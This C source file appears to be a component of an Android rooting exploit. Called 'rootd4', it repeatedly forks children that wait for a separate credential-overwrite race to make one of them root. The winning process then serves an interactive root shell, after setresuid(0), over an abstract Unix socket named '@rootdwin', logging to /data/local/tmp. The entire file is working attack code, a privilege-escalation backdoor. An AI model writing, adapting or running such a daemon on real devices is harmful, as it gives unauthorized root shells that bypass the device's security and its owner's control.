/* rootd4 — 长寿选举 daemon
 * 父进程每 1s fork 一个子进程；子进程活 600s（覆盖 tail 读到 写 cred 之间的 4-5 分钟）。
 * 子进程每 200ms getuid()；==0 的赢家绑定新 socket "@rootdwin" 并永久服务。
 * 非赢家继续在共享 socket 上 accept（保持普通服务）。
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <stddef.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <time.h>

#define LOGF "/data/local/tmp/rootd.log"
#define LIFE 600
#define FORK_US 1000000

static void lg(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    int fd = open(LOGF, O_WRONLY|O_CREAT|O_APPEND, 0644);
    if (fd >= 0) { vdprintf(fd, fmt, ap); close(fd); }
    va_end(ap);
}
static int mkabs(const char *name) {
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct sockaddr_un sa; memset(&sa, 0, sizeof sa);
    sa.sun_family = AF_UNIX;
    sa.sun_path[0] = 0;
    strncpy(sa.sun_path + 1, name, sizeof(sa.sun_path) - 2);
    socklen_t sl = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen(name));
    if (bind(s, (struct sockaddr *)&sa, sl) < 0) { int e = errno; close(s); errno = e; return -1; }
    if (listen(s, 32) < 0) { int e = errno; close(s); errno = e; return -1; }
    return s;
}
static void handle(int ls, const char *shell, const char *who) {
    int c = accept(ls, NULL, NULL);
    if (c < 0) return;
    struct ucred cr; socklen_t cl = sizeof cr;
    memset(&cr, 0, sizeof cr);
    getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &cl);
    lg("ACCEPT[%s] pid=%d peer=%d myuid=%d myeuid=%d\n", who, (int)getpid(), (int)cr.pid, (int)getuid(), (int)geteuid());
    pid_t p = fork();
    if (p == 0) {
        dup2(c, 0); dup2(c, 1); dup2(c, 2);
        if (c > 2) close(c);
        setresgid(0,0,0); setresuid(0,0,0);
        execl(shell, shell, "-i", (char *)NULL);
        _exit(127);
    }
    close(c);
}
int main(int argc, char **argv) {
    const char *shell = (argc > 1) ? argv[1] : "/system/bin/sh";
    signal(SIGCHLD, SIG_IGN);
    int s = mkabs("rootd");
    if (s < 0) { lg("bind rootd: %d\n", errno); return 1; }
    lg("rootd4 up pid=%d uid=%d life=%ds fork=%dms\n", (int)getpid(), (int)getuid(), LIFE, FORK_US/1000);
    for (;;) {
        pid_t p = fork();
        if (p == 0) {
            long t0 = (long)time(NULL);
            for (;;) {
                if (getuid() == 0 || geteuid() == 0) {
                    int ws = mkabs("rootdwin");
                    lg("WINNER pid=%d uid=%d euid=%d win_sock=%s\n",
                       (int)getpid(), (int)getuid(), (int)geteuid(), ws >= 0 ? "OK" : "FAIL");
                    if (ws >= 0) { for (;;) handle(ws, shell, "WIN"); }
                    for (;;) handle(s, shell, "WIN");
                }
                struct timeval tv = {0, 200000};
                fd_set rf; FD_ZERO(&rf); FD_SET(s, &rf);
                int r = select(s+1, &rf, NULL, NULL, &tv);
                if (r > 0) handle(s, shell, "sh");
                if ((long)time(NULL) - t0 > LIFE) _exit(0);
            }
        }
        usleep(FORK_US);
    }
}
